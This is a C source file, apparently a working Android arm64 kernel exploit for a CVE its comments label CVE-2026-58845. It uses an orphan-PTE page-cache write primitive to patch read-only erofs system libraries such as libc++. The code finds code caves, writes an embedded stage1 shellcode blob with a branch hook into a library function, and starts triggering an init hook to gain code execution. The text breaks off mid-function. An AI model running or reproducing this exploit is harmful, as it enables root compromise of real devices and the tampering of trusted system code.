#define _GNU_SOURCE
#include <errno.h>
#include <fcntl.h>
#include <sched.h>
#include <setjmp.h>
#include <signal.h>
#include <stdarg.h>
#include <stdint.h>
#include <stdio.h>
#include <stdlib.h>
#include <string.h>
#include <time.h>
#include <sys/mman.h>
#include <sys/stat.h>
#include <sys/syscall.h>
#include <sys/types.h>
#include <sys/vfs.h>
#include <sys/wait.h>
#include <unistd.h>
#include <elf.h>
#include "blob_meta.h"

#ifndef MAP_FIXED_NOREPLACE
#define MAP_FIXED_NOREPLACE 0x100000
#endif

extern const unsigned char stage1_blob_start[];
extern const unsigned char stage1_blob_end[];

/* Persistent stage log: single write() + fsync per line so the last message
 * survives a panic/reboot and is visible even if adb loses buffered output. */
static int g_stage_fd = -1;

static void stage_open(void)
{
    g_stage_fd = open("/data/local/tmp/cve58845.stage",
                      O_WRONLY | O_CREAT | O_TRUNC | O_CLOEXEC, 0644);
    if (g_stage_fd >= 0) fsync(g_stage_fd);
}

static void stage_logf(const char *fmt, ...)
{
    char buf[512];
    size_t n = 0;
    va_list ap;
    int m;
    memcpy(buf, "STAGE ", 6);
    n = 6;
    va_start(ap, fmt);
    m = vsnprintf(buf + n, sizeof(buf) - n - 1, fmt, ap);
    va_end(ap);
    if (m < 0) m = 0;
    n += (size_t)m;
    if (n > sizeof(buf) - 2) n = sizeof(buf) - 2;
    buf[n++] = '\n';
    if (g_stage_fd >= 0) {
        ssize_t w = write(g_stage_fd, buf, n);
        (void)w;
        fsync(g_stage_fd);
    }
    {
        ssize_t w = write(2, buf, n);
        (void)w;
    }
}

/* Dirty PTEs that point at erofs folios cannot be zapped: zap_present_folio_ptes()
 * calls folio_mark_dirty(), and erofs a_ops has no dirty_folio (NULL deref).
 * A helper process sharing this mm keeps mm_users > 0 after the main process
 * exits, so exit_mmap() does not run and the dirty PTEs are never zapped.
 * The helper closes its fds and sleeps forever; it is released on reboot. */
static int g_keeper_pid = -1;

static inline long ksys2(long nr, long a0, long a1)
{
    register long x0 __asm__("x0") = a0;
    register long x1 __asm__("x1") = a1;
    register long x8 __asm__("x8") = nr;
    __asm__ volatile("svc #0" : "+r"(x0) : "r"(x1), "r"(x8) : "memory");
    return x0;
}

static int keeper_fn(void *arg)
{
    (void)arg;
    for (long fd = 0; fd < 1024; fd++)
        (void)ksys2(57 /* close */, fd, 0);
    static const struct timespec ts = { 3600, 0 };
    for (;;)
        (void)ksys2(101 /* nanosleep */, (long)&ts, 0);
    return 0;
}

static int ensure_mm_keeper(void)
{
    if (g_keeper_pid > 0) return 0;
    void *stack = mmap(NULL, 0x10000, PROT_READ | PROT_WRITE,
                       MAP_PRIVATE | MAP_ANONYMOUS, -1, 0);
    if (stack == MAP_FAILED) {
        stage_logf("keeper mmap stack failed errno=%d", errno);
        return -1;
    }
    int pid = clone(keeper_fn, (char *)stack + 0x10000, CLONE_VM | SIGCHLD, NULL);
    if (pid < 0) {
        stage_logf("keeper clone failed errno=%d", errno);
        munmap(stack, 0x10000);
        return -1;
    }
    if (pid == 0) {
        /* In case a libc clone wrapper ever returns in the child. */
        for (;;) (void)ksys2(101 /* nanosleep */, (long)&(struct timespec){ 3600, 0 }, 0);
    }
    g_keeper_pid = pid;
    stage_logf("keeper spawned pid=%d (shares mm; prevents dirty-erofs-PTE zap on exit)", pid);
    return 0;
}

#ifndef EROFS_SUPER_MAGIC
#define EROFS_SUPER_MAGIC 0xE0F5E1E2
#endif

static int is_erofs_path(const char *path)
{
    struct statfs s;
    if (statfs(path, &s) != 0) return 0;
    return (unsigned long)s.f_type == (unsigned long)EROFS_SUPER_MAGIC;
}

static sigjmp_buf g_jb;
static volatile int g_sys_done;
static unsigned long g_linker_gadget;

__attribute__((noreturn)) static void after_syscall(void)
{
    g_sys_done = 1;
    siglongjmp(g_jb, 1);
    __builtin_unreachable();
}

__attribute__((naked)) static void jump_syscall(unsigned long pc, unsigned long a0,
        unsigned long a1, unsigned long a2, unsigned long nr, unsigned long lr)
{
    __asm__ volatile(
        "mov x16, x0\n"
        "mov x8, x4\n"
        "mov x30, x5\n"
        "mov x0, x1\n"
        "mov x1, x2\n"
        "mov x2, x3\n"
        "br x16\n");
}

static int trigger_madvise(unsigned long addr, unsigned long len, int advice)
{
    g_sys_done = 0;
    if (sigsetjmp(g_jb, 1) == 0) {
        jump_syscall(g_linker_gadget, addr, len, (unsigned long)advice,
                     __NR_madvise, (unsigned long)after_syscall);
        return -1;
    }
    return g_sys_done ? 0 : -1;
}

static unsigned long find_linker_svc(void)
{
    const unsigned long svc_off = 0xbabf8UL;
    FILE *f = fopen("/proc/self/maps", "r");
    if (!f) return 0;
    char line[2048];
    unsigned long addr = 0;
    while (fgets(line, sizeof(line), f)) {
        unsigned long start, end, off;
        char perms[8];
        char path[1024];
        path[0] = 0;
        if (sscanf(line, "%lx-%lx %7s %lx %*s %*s %1023[^\n]",
                   &start, &end, perms, &off, path) < 4)
            continue;
        if (!strstr(path, "linker64") || !strchr(perms, 'x'))
            continue;
        if (off <= svc_off && svc_off < off + (end - start)) {
            addr = start + (svc_off - off);
            break;
        }
    }
    fclose(f);
    if (addr) return addr;

    int fd = open("/system/bin/linker64", O_RDONLY);
    if (fd < 0) fd = open("/apex/com.android.runtime/bin/linker64", O_RDONLY);
    if (fd < 0) return 0;
    off_t sz = lseek(fd, 0, SEEK_END);
    lseek(fd, 0, SEEK_SET);
    void *m = mmap(NULL, (size_t)sz, PROT_READ | PROT_EXEC, MAP_PRIVATE, fd, 0);
    close(fd);
    if (m == MAP_FAILED) return 0;
    if (svc_off + 4 > (unsigned long)sz) return 0;
    return (unsigned long)m + svc_off;
}

static unsigned long g_dest_candidates[] = {
    0x1000000000UL, 0x1100000000UL, 0x1200000000UL, 0x1300000000UL,
    0x1400000000UL, 0x1500000000UL, 0x1600000000UL, 0x1700000000UL,
    0x1800000000UL, 0x1900000000UL, 0x1a00000000UL, 0x1b00000000UL,
    0x1c00000000UL, 0x1d00000000UL, 0x1e00000000UL, 0x1f00000000UL,
    0x2000000000UL, 0x3000000000UL, 0x4000000000UL, 0x5000000000UL,
    0x6000000000UL, 0x7000000000UL,
};

static unsigned long choose_dest(void)
{
    for (size_t i = 0; i < sizeof(g_dest_candidates)/sizeof(g_dest_candidates[0]); i++) {
        unsigned long a = g_dest_candidates[i] & ~0x1fffffUL;
        void *p = mmap((void *)a, 0x20000, PROT_NONE,
                       MAP_PRIVATE | MAP_ANONYMOUS | MAP_FIXED_NOREPLACE, -1, 0);
        if (p == (void *)a) {
            munmap(p, 0x20000);
            return a;
        }
    }
    return 0;
}

/* Write len bytes into the page cache of an open file at page-aligned target page.
 * Uses CVE-2026-58845: padded 1-page VMA after mremap -> do_fault_around maps
 * file page `target_page` as an orphan PTE at A+0x1000; overlay a MAP_SHARED
 * anonymous VMA over the orphan range, then make the orphan PTE writable via
 * mprotect() instead of a write fault.
 *
 * Why mprotect: on erofs, a_ops has no dirty_folio; a write fault goes
 * do_wp_page -> wp_page_shared -> fault_dirty_shared_page -> folio_mark_dirty
 * -> NULL a_ops->dirty_folio -> panic (CONFIG_PANIC_ON_OOPS=1). The shmem
 * overlay VMA has no page_mkwrite, noop bdi (mapping_can_writeback false),
 * and VM_SOFTDIRTY set, so vma_wants_writenotify() is false: mprotect installs
 * PTE_WRITE/DBM directly through pte_modify(), with no folio dirtying.
 */
static int write_pagecache_chunk(int fd, unsigned long target_page,
                                 unsigned int inpage, const void *data,
                                 size_t len, const char *tag)
{
    unsigned long vma_len = 0x4000;
    off_t map_off = (off_t)(target_page - 1) * 4096;
    unsigned long dest, old_vma;
    unsigned char *chk = NULL;

    if (target_page < 1) {
        fprintf(stderr, "[!] target page 0 cannot be written by orphan-PTE primitive\n");
        return -1;
    }
    if (inpage + len > 4096) return -1;
    chk = malloc(len ? len : 1);
    if (!chk) { fprintf(stderr, "[!] chk malloc failed\n"); return -1; }
    stage_logf("chunk enter tag=%s page=%lu inpage=0x%x len=%zu",
               tag ? tag : "?", target_page, inpage, len);

    /* Make sure the target page is in page cache (uptodate) for fault-around. */
    if (pread(fd, chk, 1, (off_t)target_page * 4096) != 1) {
        fprintf(stderr, "[!] pread target page %lu failed: %s\n", target_page, strerror(errno));
        free(chk);
        return -1;
    }
    stage_logf("chunk pread page ok");

    void *vma = mmap(NULL, vma_len, PROT_READ, MAP_PRIVATE, fd, map_off);
    if (vma == MAP_FAILED) {
        fprintf(stderr, "[!] mmap 4-page padded VMA failed: %s\n", strerror(errno));
        free(chk);
        return -1;
    }
    old_vma = (unsigned long)vma;
    stage_logf("chunk padded vma=0x%lx map_off=0x%llx", old_vma, (unsigned long long)map_off);

    /* Enter madvise_vma_pad_pages() with IP inside the linker64 VMA. */
    if (trigger_madvise(old_vma + 0x1000, 0x3000, MADV_DONTNEED) != 0) {
        fprintf(stderr, "[!] linker64 madvise gadget failed\n");
        free(chk);
        return -1;
    }
    stage_logf("chunk madvise pad ok");

    dest = choose_dest();
    if (!dest) {
        fprintf(stderr, "[!] no free 2MB-aligned destination\n");
        free(chk);
        return -1;
    }
    errno = 0;
    void *n = mremap((void *)old_vma, 0x1000, 0x1000,
                     MREMAP_MAYMOVE | MREMAP_FIXED, (void *)dest);
    if (n != (void *)dest) {
        fprintf(stderr, "[!] mremap -> 0x%lx failed: %s\n", dest, strerror(errno));
        free(chk);
        return -1;
    }
    munmap((void *)(old_vma + 0x1000), 0x3000);
    stage_logf("chunk mremap dest=0x%lx ok", dest);

    /* Fault the 1-page VMA so do_fault_around writes orphan PTE(s) beyond vm_end. */
    (void)*(volatile unsigned char *)dest;
    stage_logf("chunk fault-around done");

    /* Cover orphan PTEs 1..15 with a MAP_SHARED anon VMA. No VMA existed in
     * this range, so do_vmi_munmap() does not zap the orphan PTEs.
     * Map PROT_READ first, then mprotect to writable so the orphan file PTE
     * is upgraded via pte_modify() without entering the write-fault path. */
    void *ov = mmap((void *)(dest + 0x1000), 0xf000, PROT_READ,
                    MAP_SHARED | MAP_ANONYMOUS | MAP_FIXED, -1, 0);
    if (ov != (void *)(dest + 0x1000)) {
        fprintf(stderr, "[!] overlay mmap failed: %s\n", strerror(errno));
        free(chk);
        return -1;
    }
    stage_logf("chunk overlay mapped ov=0x%lx", (unsigned long)ov);
    if (mprotect(ov, 0xf000, PROT_READ | PROT_WRITE) != 0) {
        fprintf(stderr, "[!] overlay mprotect failed: %s\n", strerror(errno));
        free(chk);
        return -1;
    }
    stage_logf("chunk mprotect RW ok page=%lu; writing %zu bytes", target_page, len);

    /* Hardware DBM write: no page fault, no folio_mark_dirty. */
    memcpy((void *)(dest + 0x1000 + inpage), data, len);
    stage_logf("chunk store done");

    /* Verify through the read-only fd: should observe modified page cache. */
    if (pread(fd, chk, len, (off_t)target_page * 4096 + inpage) != (ssize_t)len ||
        memcmp(chk, data, len) != 0) {
        fprintf(stderr, "[!] page-cache verify failed (%s)\n", tag ? tag : "");
        free(chk);
        return -1;
    }
    stage_logf("chunk verify ok");
    free(chk);
    return 0;
}

static int patch_file_pagecache(int fd, off_t file_off, const void *data, size_t len,
                                const char *tag)
{
    const unsigned char *p = (const unsigned char *)data;
    while (len) {
        unsigned long page = (unsigned long)file_off >> 12;
        unsigned int inpage = (unsigned int)file_off & 0xfff;
        size_t chunk = 4096 - inpage;
        if (chunk > len) chunk = len;
        stage_logf("patch_file %s: page=%lu inpage=0x%x len=%zu off=0x%llx",
                   tag ? tag : "?", page, inpage, chunk, (unsigned long long)file_off);
        if (write_pagecache_chunk(fd, page, inpage, p, chunk, tag) != 0)
            return -1;
        stage_logf("patch_file %s: page=%lu OK", tag ? tag : "?", page);
        p += chunk;
        file_off += chunk;
        len -= chunk;
    }
    return 0;
}

/* ---- ELF hook/cave finder (adapted from DFRoot elf_parser.c) ---- */
struct sec_info {
    uint64_t off;
    uint64_t size;
    int exec;
    char name[24];
};

static int overlaps_section(const struct sec_info *secs, int nsecs,
                            uint64_t off, uint64_t len)
{
    for (int i = 0; i < nsecs; i++) {
        if (!secs[i].size) continue;
        if (off < secs[i].off + secs[i].size && off + len > secs[i].off)
            return i + 1;
    }
    return 0;
}

static int find_code_cave(int fd, uint64_t exec_off, uint64_t exec_filesz,
                          uint64_t tail_off, size_t shellcode_size,
                          uint64_t *out_off,
                          const struct sec_info *secs, int nsecs)
{
    uint64_t page_off = tail_off & 4095;
    uint64_t slack = page_off ? 4096 - page_off : 0;
    stage_logf("cave enter exec_off=0x%llx exec_filesz=0x%llx tail=0x%llx slack=%llu size=%zu nsecs=%d",
               (unsigned long long)exec_off, (unsigned long long)exec_filesz,
               (unsigned long long)tail_off, (unsigned long long)slack,
               shellcode_size, nsecs);

    /* 1. Tail slack of the executable PT_LOAD, only if zero and not in a section. */
    if (shellcode_size > slack) {
        stage_logf("cave tail skip: need=%zu > slack=%llu",
                   shellcode_size, (unsigned long long)slack);
    } else if ((tail_off >> 12) < 1) {
        stage_logf("cave tail skip: page 0");
    } else {
        int ov = overlaps_section(secs, nsecs, tail_off, shellcode_size);
        int ov_exec = 0;
        for (int i = 0; i < nsecs; i++) {
            if (secs[i].size && tail_off < secs[i].off + secs[i].size &&
                tail_off + shellcode_size > secs[i].off && secs[i].exec)
                ov_exec = 1;
        }
        if (ov) {
            stage_logf("cave tail info: range 0x%llx+%zu overlaps section[%d]=%s off=0x%llx size=0x%llx exec=%d",
                       (unsigned long long)tail_off, shellcode_size, ov - 1,
                       secs[ov - 1].name,
                       (unsigned long long)secs[ov - 1].off,
                       (unsigned long long)secs[ov - 1].size, secs[ov - 1].exec);
        }
        unsigned char *z = malloc(shellcode_size);
        if (z) {
            ssize_t got = pread(fd, z, shellcode_size, (off_t)tail_off);
            if (got == (ssize_t)shellcode_size) {
                size_t nz = shellcode_size;
                for (size_t i = 0; i < shellcode_size; i++)
                    if (z[i] != 0) { nz = i; break; }
                if (nz == shellcode_size) {
                    /* Known DFRoot cave: the exec PT_LOAD's last page is mapped
                     * executable, and libc++ has a long zero prefix at the start
                     * of the following RW section (.data.rel.ro at 0xfe628).
                     * Permit that leading zero-prefix case, but never overlap an
                     * executable section or use nonzero bytes. */
                    if (!ov) {
                        *out_off = tail_off;
                        stage_logf("cave kind=tail-padding off=0x%llx len=%zu gap_ok",
                                   (unsigned long long)tail_off, shellcode_size);
                        free(z);
                        return 0;
                    }
                    if (!ov_exec && secs[ov - 1].off == tail_off) {
                        *out_off = tail_off;
                        stage_logf("cave warn: accepting leading zero padding of section=%s at 0x%llx (len=%zu); same tail cave class as DFRoot",
                                   secs[ov - 1].name,
                                   (unsigned long long)tail_off, shellcode_size);
                        stage_logf("cave kind=tail-zero-prefix off=0x%llx len=%zu overlap=%s",
                                   (unsigned long long)tail_off, shellcode_size,
                                   secs[ov - 1].name);
                        free(z);
                        return 0;
                    }
                    stage_logf("cave tail reject: zero range overlaps %s section[%d]=%s",
                               ov_exec ? "executable" : "misaligned", ov - 1,
                               secs[ov - 1].name);
                } else {
                    stage_logf("cave tail reject: nonzero at +0x%zx byte=0x%02x (needed %zu zero bytes)",
                               nz, z[nz], shellcode_size);
                }
            } else {
                stage_logf("cave tail reject: pread got %zd errno=%d",
                           got, errno);
            }
            free(z);
        } else {
            stage_logf("cave tail reject: malloc failed");
        }
    }

    if (!exec_filesz || exec_filesz > (1ULL << 26)) {
        stage_logf("cave fail bad exec_filesz=0x%llx",
                   (unsigned long long)exec_filesz);
        return 1;
    }
    unsigned char *buf = malloc(exec_filesz);
    if (!buf) { stage_logf("cave fail malloc"); return 1; }
    if (lseek(fd, (off_t)exec_off, SEEK_SET) < 0 ||
        read(fd, buf, exec_filesz) != (ssize_t)exec_filesz) {
        stage_logf("cave fail read exec seg errno=%d", errno);
        free(buf);
        return 1;
    }
    stage_logf("cave exec seg read ok");

    uint64_t run_start = 0, run_len = 0, max_run = 0, best = 0;
    int have_exec = 0;
    uint64_t exec_cand = 0;
    for (uint64_t i = 0; i < exec_filesz; i++) {
        if (buf[i] != 0) { run_len = 0; continue; }
        if (!run_len) run_start = exec_off + i;
        run_len++;
        if (run_len > max_run) { max_run = run_len; best = run_start; }
        if (run_len < shellcode_size) continue;

        uint64_t start = run_start;
        uint64_t end = run_start + run_len;
        int idx;
        while ((idx = overlaps_section(secs, nsecs, start, shellcode_size)) != 0) {
            uint64_t sec_end = secs[idx - 1].off + secs[idx - 1].size;
            if (sec_end <= start) break;
            start = sec_end;
            if (start + shellcode_size > end) break;
        }
        if (start + shellcode_size > end || (start >> 12) < 1) continue;
        idx = overlaps_section(secs, nsecs, start, shellcode_size);
        if (!idx) {
            *out_off = start;
            stage_logf("cave kind=gap-padding off=0x%llx",
                       (unsigned long long)start);
            free(buf);
            return 0;
        }
        if (!have_exec && secs[idx - 1].exec) {
            have_exec = 1;
            exec_cand = start;
        }
    }
    free(buf);
    if (have_exec) {
        *out_off = exec_cand;
        stage_logf("cave kind=exec-section off=0x%llx (in-section zero run)",
                   (unsigned long long)exec_cand);
        return 0;
    }
    stage_logf("cave fail no safe cave >= %zu (largest zero run %llu at 0x%llx)",
               shellcode_size, (unsigned long long)max_run, (unsigned long long)best);
    fprintf(stderr, "[!] no safe code cave >= %zu bytes (largest zero run %llu at 0x%llx)\n",
            shellcode_size, (unsigned long long)max_run, (unsigned long long)best);
    return 1;
}

static int find_hook_target(const char *lib, const char *symname,
                            uint64_t *hook_target, uint64_t *payload_target,
                            uint32_t *first_instruction, size_t shellcode_size)
{
    *hook_target = 0; *payload_target = 0;
    stage_logf("find_target enter lib=%s sym=%s", lib, symname);
    int fd = open(lib, O_RDONLY);
    if (fd < 0) { stage_logf("find_target open failed errno=%d", errno); return 1; }
    Elf64_Ehdr hdr;
    if (read(fd, &hdr, sizeof(hdr)) != (ssize_t)sizeof(hdr) ||
        memcmp(hdr.e_ident, ELFMAG, SELFMAG) != 0) {
        stage_logf("find_target bad ehdr");
        close(fd); return 1;
    }
    stage_logf("find_target ehdr shoff=0x%llx shnum=%u phnum=%u",
               (unsigned long long)hdr.e_shoff, (unsigned)hdr.e_shnum,
               (unsigned)hdr.e_phnum);
    uint64_t exec_off = 0, exec_filesz = 0, exec_vaddr = 0;
    if (lseek(fd, (off_t)hdr.e_phoff, SEEK_SET) < 0) { close(fd); return 1; }
    for (int i = 0; i < hdr.e_phnum; i++) {
        Elf64_Phdr ph;
        if (read(fd, &ph, sizeof(ph)) != (ssize_t)sizeof(ph)) { close(fd); return 1; }
        if (ph.p_type == PT_LOAD && (ph.p_flags & PF_X)) {
            exec_off = ph.p_offset; exec_filesz = ph.p_filesz; exec_vaddr = ph.p_vaddr;
            *payload_target = ph.p_offset + ph.p_filesz;
            break;
        }
    }
    stage_logf("find_target exec_off=0x%llx filesz=0x%llx vaddr=0x%llx tail=0x%llx",
               (unsigned long long)exec_off, (unsigned long long)exec_filesz,
               (unsigned long long)exec_vaddr,
               (unsigned long long)*payload_target);
    if (!exec_filesz) { stage_logf("find_target no exec seg"); close(fd); return 1; }
    if (hdr.e_shoff == 0 || hdr.e_shnum == 0) {
        stage_logf("find_target no section headers");
        close(fd); return 1;
    }
    if (lseek(fd, (off_t)hdr.e_shoff + (off_t)hdr.e_shstrndx * sizeof(Elf64_Shdr), SEEK_SET) < 0) {
        close(fd); return 1;
    }
    Elf64_Shdr strsh;
    if (read(fd, &strsh, sizeof(strsh)) != (ssize_t)sizeof(strsh)) {
        stage_logf("find_target read shstrtab failed");
        close(fd); return 1;
    }
    stage_logf("find_target shstrtab off=0x%llx size=0x%llx",
               (unsigned long long)strsh.sh_offset, (unsigned long long)strsh.sh_size);
    uint64_t dynstr = 0, dynsym_off = 0, dynsym_sz = 0;
    struct sec_info secs[256];
    int nsecs = 0;
    memset(secs, 0, sizeof(secs));
    for (int i = 0; i < hdr.e_shnum; i++) {
        Elf64_Shdr sh;
        if (lseek(fd, (off_t)(hdr.e_shoff + (uint64_t)i * sizeof(Elf64_Shdr)), SEEK_SET) < 0) break;
        if (read(fd, &sh, sizeof(sh)) != (ssize_t)sizeof(sh)) break;
        char nm[64];
        nm[0] = 0;
        if (lseek(fd, (off_t)(strsh.sh_offset + sh.sh_name), SEEK_SET) >= 0) {
            ssize_t n = read(fd, nm, sizeof(nm) - 1);
            if (n > 0) nm[n] = 0;
        }
        if (sh.sh_size && sh.sh_type != SHT_NOBITS && nsecs < 256) {
            secs[nsecs].off = sh.sh_offset;
            secs[nsecs].size = sh.sh_size;
            secs[nsecs].exec = !!(sh.sh_flags & SHF_EXECINSTR);
            snprintf(secs[nsecs].name, sizeof(secs[nsecs].name), "%s", nm);
            nsecs++;
        }
        if (!strcmp(nm, ".dynstr")) dynstr = sh.sh_offset;
        if (!strcmp(nm, ".dynsym")) { dynsym_off = sh.sh_offset; dynsym_sz = sh.sh_size; }
    }
    stage_logf("find_target sections=%d dynstr=0x%llx dynsym=0x%llx/0x%llx",
               nsecs, (unsigned long long)dynstr,
               (unsigned long long)dynsym_off, (unsigned long long)dynsym_sz);
    if (!dynstr || !dynsym_off) { stage_logf("find_target missing dynstr/dynsym"); close(fd); return 1; }
    for (uint64_t i = 0; i < dynsym_sz / sizeof(Elf64_Sym); i++) {
        Elf64_Sym sym;
        if (lseek(fd, (off_t)(dynsym_off + i * sizeof(Elf64_Sym)), SEEK_SET) < 0) break;
        if (read(fd, &sym, sizeof(sym)) != (ssize_t)sizeof(sym)) break;
        char nm[256];
        if (lseek(fd, (off_t)(dynstr + sym.st_name), SEEK_SET) < 0) continue;
        ssize_t n = read(fd, nm, sizeof(nm) - 1);
        if (n <= 0) continue;
        nm[n] = 0;
        if (!strcmp(nm, symname)) {
            *hook_target = sym.st_value - exec_vaddr + exec_off;
            break;
        }
    }
    if (!*hook_target) { stage_logf("find_target symbol not found"); close(fd); return 1; }
    stage_logf("find_target symbol found hook=0x%llx", (unsigned long long)*hook_target);
    if (lseek(fd, (off_t)*hook_target, SEEK_SET) < 0 ||
        read(fd, first_instruction, 4) != 4) {
        stage_logf("find_target read hook insn failed");
        close(fd); return 1;
    }
    stage_logf("find_target hook first insn=0x%08x", *first_instruction);
    for (int adv = 0; adv < 2; adv++) {
        switch (*first_instruction) {
        case 0xd503233f: /* PACIASP */
        case 0xd503237f: /* PACIBSP */
        case 0xd503241f: /* BTI */
        case 0xd503245f: /* BTI c */
        case 0xd503249f: /* BTI j */
        case 0xd50324df: /* BTI jc */
            *hook_target += 4;
            if (lseek(fd, (off_t)*hook_target, SEEK_SET) < 0 ||
                read(fd, first_instruction, 4) != 4) { close(fd); return 1; }
            continue;
        default: break;
        }
        break;
    }
    {
        int hidx = overlaps_section(secs, nsecs, *hook_target, 4);
        if (!hidx || !secs[hidx - 1].exec) {
            stage_logf("find_target hook 0x%llx not in exec section (idx=%d)",
                       (unsigned long long)*hook_target, hidx);
            close(fd); return 1;
        }
        fprintf(stderr, "[*] hook section=%s exec=%d file_off=0x%llx\n",
                secs[hidx - 1].name, secs[hidx - 1].exec,
                (unsigned long long)*hook_target);
        stage_logf("find_target hook section=%s exec=%d file_off=0x%llx",
                   secs[hidx - 1].name, secs[hidx - 1].exec,
                   (unsigned long long)*hook_target);
    }
    stage_logf("find_target calling find_code_cave");
    int rc = find_code_cave(fd, exec_off, exec_filesz, *payload_target,
                            shellcode_size, payload_target, secs, nsecs);
    stage_logf("find_target find_code_cave rc=%d cave=0x%llx", rc,
               (unsigned long long)*payload_target);
    close(fd);
    return rc ? 1 : 0;
}

static const char *resolve_lib(const char *name, char *buf, size_t bufsz)
{
    FILE *f = fopen("/proc/self/maps", "r");
    if (f) {
        char line[2048];
        while (fgets(line, sizeof(line), f)) {
            char *slash = strchr(line, '/');
            if (!slash || !strstr(slash, name)) continue;
            char *nl = strchr(slash, '\n');
            if (nl) *nl = 0;
            if (access(slash, R_OK) == 0) {
                snprintf(buf, bufsz, "%s", slash);
                fclose(f);
                return buf;
            }
        }
        fclose(f);
    }
    snprintf(buf, bufsz, "/system/lib64/%s", name);
    if (access(buf, R_OK) == 0) return buf;
    if (!strcmp(name, "libc++.so")) {
        snprintf(buf, bufsz, "/apex/com.android.runtime/lib64/libc++.so");
        if (access(buf, R_OK) == 0) return buf;
    }
    return NULL;
}

static uint32_t arm64_b(uint64_t from, uint64_t to)
{
    int64_t d = (int64_t)(to - from) >> 2;
    return 0x14000000u | ((uint32_t)d & 0x03ffffffu);
}

static int patch_hook(const char *lib, const char *sym, const char *img_path)
{
    uint64_t hook_off = 0, shell_off = 0;
    uint32_t first_insn = 0;
    stage_logf("patch_hook enter lib=%s sym=%s img=%s", lib, sym, img_path);
    int fd = open(lib, O_RDONLY);
    if (fd < 0) { stage_logf("patch_hook open failed errno=%d", errno); fprintf(stderr, "[!] open %s: %s\n", lib, strerror(errno)); return -1; }
    if (find_hook_target(lib, sym, &hook_off, &shell_off, &first_insn, STAGE1_LEN)) {
        stage_logf("patch_hook find_hook_target failed");
        fprintf(stderr, "[!] find_hook_target failed for %s (%s)\n", lib, sym);
        close(fd); return -1;
    }
    stage_logf("patch_hook targets hook=0x%llx cave=0x%llx first=0x%08x",
               (unsigned long long)hook_off, (unsigned long long)shell_off, first_insn);
    if ((hook_off >> 12) == 0 || (shell_off >> 12) == 0) {
        fprintf(stderr, "[!] hook/cave on page 0: hook=0x%llx cave=0x%llx\n",
                (unsigned long long)hook_off, (unsigned long long)shell_off);
        close(fd); return -1;
    }
    if (shell_off + STAGE1_LEN > (uint64_t)lseek(fd, 0, SEEK_END) ||
        (hook_off >= shell_off && hook_off < shell_off + STAGE1_LEN)) {
        fprintf(stderr, "[!] invalid cave/hook overlap\n");
        close(fd); return -1;
    }
    unsigned char blob[STAGE1_LEN];
    memset(blob, 0, sizeof(blob));
    size_t copy = (size_t)(stage1_blob_end - stage1_blob_start);
    if (copy > sizeof(blob)) copy = sizeof(blob);
    memcpy(blob, stage1_blob_start, copy);

    if (strlen(img_path) >= 192) { fprintf(stderr, "[!] image path too long\n"); close(fd); return -1; }
    memset(blob + STAGE1_IMG_PATH_OFF, 0, 192);
    memcpy(blob + STAGE1_IMG_PATH_OFF, img_path, strlen(img_path));

    uint32_t first_copy;
    memcpy(&first_copy, &first_insn, 4);
    memcpy(blob + STAGE1_FIRST_INST_OFF, &first_copy, 4);
    uint32_t br_back = arm64_b(shell_off + STAGE1_BRANCH_BACK_OFF, hook_off + 4);
    memcpy(blob + STAGE1_BRANCH_BACK_OFF, &br_back, 4);
    uint32_t br_hook = arm64_b(hook_off, shell_off);

    printf("patching %s: hook=0x%llx cave=0x%llx first=0x%08x len=%u\n",
           lib, (unsigned long long)hook_off, (unsigned long long)shell_off,
           first_insn, STAGE1_LEN);
    stage_logf("patch_hook prepared blob: hook=0x%llx cave=0x%llx first=0x%08x len=%u",
               (unsigned long long)hook_off, (unsigned long long)shell_off,
               first_insn, STAGE1_LEN);
    stage_logf("patch_hook preflight start cave=0x%llx", (unsigned long long)shell_off);

    /* Preflight: write the unchanged cave bytes through the exact mprotect
     * primitive. This proves the erofs-safe path works before changing code. */
    {
        unsigned char *orig = malloc(STAGE1_LEN);
        if (!orig || pread(fd, orig, STAGE1_LEN, (off_t)shell_off) != (ssize_t)STAGE1_LEN) {
            stage_logf("patch_hook preflight pread failed errno=%d", errno);
            fprintf(stderr, "[!] pread cave failed\n");
            free(orig); close(fd); return -1;
        }
        stage_logf("patch_hook preflight pread ok; calling patch_file_pagecache");
        int pr = patch_file_pagecache(fd, (off_t)shell_off, orig, STAGE1_LEN, "preflight");
        free(orig);
        if (pr != 0) { stage_logf("patch_hook preflight failed"); close(fd); return -1; }
        stage_logf("patch_hook preflight OK");
    }

    if (patch_file_pagecache(fd, (off_t)shell_off, blob, STAGE1_LEN, "stage1") != 0) {
        stage_logf("patch_hook stage1 write failed");
        close(fd); return -1;
    }
    stage_logf("patch_hook stage1 write returned OK; verifying blob");
    {
        unsigned char *vb = malloc(STAGE1_LEN);
        if (!vb || pread(fd, vb, STAGE1_LEN, (off_t)shell_off) != (ssize_t)STAGE1_LEN ||
            memcmp(vb, blob, STAGE1_LEN) != 0) {
            fprintf(stderr, "[!] stage1 blob verify failed\n");
            free(vb); close(fd); return -1;
        }
        free(vb);
        stage_logf("patch_hook stage1 blob verified in page cache");
    }
    stage_logf("patch_hook hook write start off=0x%llx", (unsigned long long)hook_off);
    if (patch_file_pagecache(fd, (off_t)hook_off, &br_hook, 4, "hook") != 0) {
        stage_logf("patch_hook hook write failed");
        close(fd); return -1;
    }
    stage_logf("patch_hook hook write returned OK; verifying");
    unsigned char vb[4];
    if (pread(fd, vb, 4, (off_t)hook_off) != 4 || memcmp(vb, &br_hook, 4) != 0) {
        stage_logf("patch_hook hook verify failed");
        fprintf(stderr, "[!] hook verify failed\n");
        close(fd); return -1;
    }
    close(fd);
    stage_logf("patch_hook success lib=%s hook=0x%llx cave=0x%llx",
               lib, (unsigned long long)hook_off, (unsigned long long)shell_off);
    printf("%s patched in page cache\n", lib);
    return 0;
}

static int patch_stage2_path(const char *img_path)
{
    int fd = open(img_path, O_RDWR);
    if (fd < 0) {
        fprintf(stderr, "[!] open image O_RDWR failed: %s\n", strerror(errno));
        return -1;
    }
    unsigned char buf[192];
    memset(buf, 0, sizeof(buf));
    if (strlen(img_path) >= sizeof(buf)) { close(fd); return -1; }
    memcpy(buf, img_path, strlen(img_path));
    off_t off = (off_t)STAGE2_FILE_OFF + STAGE2_IMG_PATH_OFF;
    if (pwrite(fd, buf, sizeof(buf), off) != (ssize_t)sizeof(buf)) {
        fprintf(stderr, "[!] pwrite stage2 path failed: %s\n", strerror(errno));
        close(fd); return -1;
    }
    fsync(fd);
    close(fd);
    return 0;
}

static void trigger_init_hook(void)
{
    printf("triggering init hook via double-fork orphan...\n");
    int pid = fork();
    if (pid == 0) {
        int pid2 = fork();
